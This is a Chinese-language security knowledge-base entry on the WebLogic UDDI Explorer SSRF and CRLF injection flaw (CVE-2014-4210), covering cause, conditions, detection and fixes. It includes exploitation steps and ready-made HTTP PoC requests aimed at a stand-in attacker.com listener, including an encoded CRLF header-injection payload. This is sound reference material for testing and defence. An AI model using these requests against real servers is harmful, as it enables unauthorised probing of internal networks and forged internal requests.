---
id: web-java-component-weblogic-uddi-searchpublicregistries-ssrf-crlf
title: WebLogic UDDI Explorer SearchPublicRegistries SSRF 与 CRLF 注入（CVE-2014-4210）
type: scenario
domain: web
path: web/java/component/weblogic
technique: weblogic-uddi-operator-ssrf-crlf-injection
tags:
- java
- weblogic
- uddi
- ssrf
- crlf
- cve-2014-4210
- internal-service
- canary
cve:
- CVE-2014-4210
severity: medium
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V952
  verified_at: '2026-11-18T04:46:36+08:00'
  notes: 已对照原文核对：SearchPublicRegistries.jsp operator SSRF、GET/POST 两种形态、CRLF payload 与 nc 观察到的 POST /exp HTTP/1.11 + X-CLRF 头结构一致；CVE-2014-4210 归属与原文标注一致；原文未给受影响版本区间，未设 versions。未复现。
url: /docs/web/java/component/weblogic/web-java-component-weblogic-uddi-searchpublicregistries-ssrf-crlf/
draft: false
kb_aliases:
- CVE-2014-4210
- WebLogic UDDI SSRF
- SearchPublicRegistries.jsp
- uddiexplorer SSRF
- WebLogic CRLF 注入
- operator 参数 SSRF
---

## 一句话结论

WebLogic 的 UDDI Explorer 搜索页 `SearchPublicRegistries.jsp` 把 `operator` 参数当作要查询的 UDDI 注册表地址，未校验目标就由服务端发起 SOAP/HTTP 请求，因此可做半盲 SSRF（错误与状态可判定内部主机/端口是否可达）；由于该值被直接拼进出站请求行，`%20` 加 `%0A` 还能 CRLF 注入额外请求头，控制目标服务发往内网的原始请求。

## 原理

- UDDI Explorer 用于查询公共/远程 UDDI 注册表，`operator` 参数就是注册表 URL。服务端收到搜索请求后，会用内置 HTTP/SOAP 客户端向该 URL 发送 `find_business` 查询。
- 参数没有做协议、主机或私网校验，攻击者可以填任意内网地址（如 `http://127.0.0.1:8080/`、`http://10.0.0.5:9200/`）。返回页会根据连接结果给出不同错误/状态，形成半盲 oracle：能连上并返回内容、能连上但解析失败、连接被拒绝/超时，三者可区分。
- **CRLF 注入**：把 `operator` 构造成 `http://attacker:4000/exp HTTP/1.11%0AX-CLRF: Injected%0A`，URL 中的 `%20`（空格）和 `%0A`（换行）在拼进请求行后变成实际的分隔与换行。服务端最终发出的请求行/头被攻击者控制，例如请求行变成 `POST /exp HTTP/1.11`，并附加 `X-CLRF: Injected` 头，后接 SOAP body。这证明攻击者不仅能选择目标，还能改写发往内网的 HTTP 报文结构，可用于打只接受特定头/方法的内部接口，或构造请求走私类原语。
- 为什么能当 canary：让 `operator` 指向攻击者控制的 HTTP 服务，若收到 WebLogic 发出的 SOAP 请求，即证明该 WebLogic 可达外网，且可作为跳板向内网发送任意请求；也可反过来在入口 SSRF 中请求该 UDDI 端点，把命中转成对 canary 的回连。

## 触发条件

- 目标 WebLogic 部署了 UDDI Explorer（默认路径 `/uddiexplorer/`），版本受 CVE-2014-4210 影响（老版本 WebLogic）。
- 目标能访问攻击者地址或指定内网地址；出站 HTTP 未被代理白名单限制。
- 需要能向 UDDI Explorer 发送请求（直接访问或通过入口 SSRF）。

## 利用步骤

1. 探测 `/uddiexplorer/SearchPublicRegistries.jsp` 是否存在（GET/POST 均可）。
2. 提交 `operator=http://CANARY/`，在 canary 侧观察是否收到 WebLogic 发出的 SOAP 请求；收到即确认 SSRF 与出网能力。
3. 把 `operator` 换成内网地址与端口，通过返回页的错误/状态判断存活与协议（HTTP 服务、端口关闭、超时）。
4. 需要注入头时，使用 CRLF payload：`operator=http://attacker:4000/exp%20HTTP/1.11%0AX-CLRF:%20Injected%0A`；在 attacker 的 nc/HTTP 服务上查看收到的请求行与头。
5. 结合内网服务特征（SOAPAction、Content-Type）构造后续请求，或把该端点作为 canary 嵌入更大的盲 SSRF 链。

## PoC

```http
POST /uddiexplorer/SearchPublicRegistries.jsp HTTP/1.1
Host: target:7001
Content-Type: application/x-www-form-urlencoded
Content-Length: 137

operator=http%3A%2F%2FCANARY&rdoSearch=name&txtSearchname=test&txtSearchkey=&txtSearchfor=&selfor=Business+location&btnSubmit=Search
```

```http
GET /uddiexplorer/SearchPublicRegistries.jsp?operator=http%3A%2F%2FCANARY&rdoSearch=name&txtSearchname=test&txtSearchkey=&txtSearchfor=&selfor=Business+location&btnSubmit=Search HTTP/1.1
Host: target:7001
```

```http
GET /uddiexplorer/SearchPublicRegistries.jsp?operator=http://attacker.com:4000/exp%20HTTP/1.11%0AX-CLRF%3A%20Injected%0A&rdoSearch=name&txtSearchname=sdf&txtSearchkey=&txtSearchfor=&selfor=Business+location&btnSubmit=Search HTTP/1.0
Host: target:7001
```

在攻击者监听端观察到的核心请求结构：

```text
POST /exp HTTP/1.11
X-CLRF: Injected HTTP/1.1
Content-Type: text/xml; charset=UTF-8
soapAction: ""
Host: attacker.com:4000
...
<?xml version="1.0"?><env:Envelope ...><env:Body><find_business ...><name>sdf</name></find_business></env:Body></env:Envelope>
```

## 变体与关联

- 变体：把 `operator` 指向内网其他 UDDI/HTTP 服务，利用服务端 SOAP 客户端做协议探测；CRLF 注入可用于向只接受特定头的内部管理接口发请求。
- 关联：[[web-generic-ssrf-internal-service-canary-endpoint-catalog]]——UDDI 端点在 canary 端点库中的位置。
- 关联：[[web-generic-crlf-php-memcached-key-injection]]——CRLF 注入到下游缓存的另一类利用。
- 关联：[[web-java-component-weblogic-cve-2020-14882-wls-console-path-traversal-mvel]]——同产品的未授权 console RCE，可在拿到内网 WebLogic 后进一步利用。
- 边界：高版本 WebLogic 移除/加固 UDDI Explorer、出站代理白名单、URL 校验严格时失效；SOAP 响应通常不回显给前端，纯盲场景需依赖 canary 或错误差异。

## 检测与防御

- 检测：`/uddiexplorer/SearchPublicRegistries.jsp` 的 `operator` 参数包含外部或私网地址；WebLogic 进程对内部管理端口发起 SOAP 请求；出站请求行中出现异常 HTTP 版本（如 `HTTP/1.11`）或注入头。
- 防御：升级 WebLogic 并移除 UDDI Explorer；对 `operator` 做严格 URL 白名单（仅允许已知注册表）；禁止服务端访问私网/回环；统一出站代理；WAF 拦截参数中的 CR/LF 编码。
